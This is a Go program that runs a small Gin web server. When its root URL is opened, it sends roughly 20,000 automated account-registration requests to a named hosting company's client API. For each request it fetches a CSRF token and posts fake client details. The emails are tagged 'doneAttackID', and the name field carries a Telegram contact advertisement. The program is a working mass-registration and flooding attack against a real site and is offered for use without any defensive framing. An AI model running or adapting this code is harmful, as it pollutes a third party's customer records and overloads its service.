package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
)

const (
	baseURL       = "https://www.sohobcom.ye"
	csrfEndpoint  = baseURL + "/api/auth/csrf"
	endpointURL   = baseURL + "/api/whmcs/clients"
	totalRequests = 20000
)

type CSRFResponse struct {
	CSRFToken string `json:"csrfToken"`
}

type NewClientPayload struct {
	AccountType string `json:"accountType"`
	Address1    string `json:"address1"`
	Address2    string `json:"address2"`
	City        string `json:"city"`
	Country     string `json:"country"`
	Currency    string `json:"currency"`
	Email       string `json:"email"`
	Firstname   string `json:"firstname"`
	Lang        string `json:"lang"`
	Lastname    string `json:"lastname"`
	Password    string `json:"password"`
	Phonenumber string `json:"phonenumber"`
	Postcode    string `json:"postcode"`
	Secondname  string `json:"secondname"`
	State       string `json:"state"`
	Thirdname   string `json:"thirdname"`
}

type RequestResult struct {
	ID     int
	Status int
	Body   string
	Err    error
}

func fetchCSRFToken(client *http.Client) (string, error) {
	req, err := http.NewRequest(http.MethodGet, csrfEndpoint, nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Accept", "application/json")

	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return "", fmt.Errorf("unexpected csrf status: %d", resp.StatusCode)
	}

	for _, c := range resp.Cookies() {
		if c.Name == "client_csrf" && c.Value != "" {
			return c.Value, nil
		}
	}

	var csrfResp CSRFResponse
	if err := json.NewDecoder(resp.Body).Decode(&csrfResp); err != nil {
		return "", err
	}
	if csrfResp.CSRFToken == "" {
		return "", fmt.Errorf("empty csrfToken in response")
	}

	return csrfResp.CSRFToken, nil
}

func sendRequest(client *http.Client, id int, csrfToken string, payload []byte) RequestResult {
	req, err := http.NewRequest(http.MethodPost, endpointURL, bytes.NewReader(payload))
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}

	req.Header.Set("Accept", "application/json")
	req.Header.Set("Content-Type", "application/json")
	req.AddCookie(&http.Cookie{Name: "client_csrf", Value: csrfToken})

	resp, err := client.Do(req)
	if err != nil {
		return RequestResult{ID: id, Err: err}
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return RequestResult{
			ID:     id,
			Status: resp.StatusCode,
			Err:    err,
		}
	}

	return RequestResult{
		ID:     id,
		Status: resp.StatusCode,
		Body:   strings.TrimSpace(string(body)),
	}
}

func logResult(logger *slog.Logger, result RequestResult) {
	if result.Err != nil {
		logger.Error(
			"request failed",
			"request", result.ID,
			"status", result.Status,
			"reason", result.Err.Error(),
		)
		return
	}

	reason := result.Body
	if reason == "" {
		reason = http.StatusText(result.Status)
	}

	if result.Status >= 200 && result.Status < 300 {
		logger.Info(
			"request succeeded",
			"request", result.ID,
			"status", result.Status,
			"reason", reason,
		)
		return
	}

	logger.Error(
		"request failed",
		"request", result.ID,
		"status", result.Status,
		"reason", reason,
	)
}

func run() {
	file, _ := os.OpenFile("log.txt", os.O_CREATE|os.O_RDWR|os.O_APPEND, 0777)
	multiIO := io.MultiWriter(os.Stdout, file)

	log := slog.New(slog.NewTextHandler(multiIO, nil))

	client := &http.Client{
		Timeout: 20 * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	for i := 3; i <= totalRequests; i++ {
		csrfToken, err := fetchCSRFToken(client)
		if err != nil {
			log.Error("failed to fetch csrf token", "request", i, "reason", err.Error())
			continue
		}

		body, err := payload(i)
		if err != nil {
			log.Error("failed to marshal request payload", "request", i, "reason", err.Error())
			continue
		}

		result := sendRequest(client, i, csrfToken, body)
		logResult(log, result)
	}
}

func payload(increment int) ([]byte, error) {
	return json.Marshal(NewClientPayload{
		AccountType: "individual",
		Address1:    "N/A",
		Address2:    "",
		City:        "N/A",
		Country:     "YE",
		Currency:    "USD",
		Email:       fmt.Sprintf("doneAttackID%d@gmail.com", increment),
		Firstname:   "للتواصل معي على تلجرام @CobraaSupport",
		Lang:        "ar",
		Lastname:    "الدوعني",
		Password:    "2ZVupiH)xxcC+n3",
		Phonenumber: "0000000000",
		Postcode:    "00000",
		Secondname:  "علي سعيد",
		State:       "N/A",
		Thirdname:   "",
	})
}

func startA(ctx *gin.Context) {
	go run()
	ctx.JSON(200, gin.H{
		"mesaage": "s",
	})
}

func getLogs(ctx *gin.Context) {
	data, err := os.ReadFile("log.txt")
	if err != nil {
		ctx.JSON(500, gin.H{
			"ERR": err.Error(),
		})
		return
	}

	ctx.Data(200, "text/plain; charset=utf-8", data)
}

func main() {
	app := gin.Default()
	app.GET("/", startA)
	app.GET("/log", getLogs)
	app.Run(":8080")
}
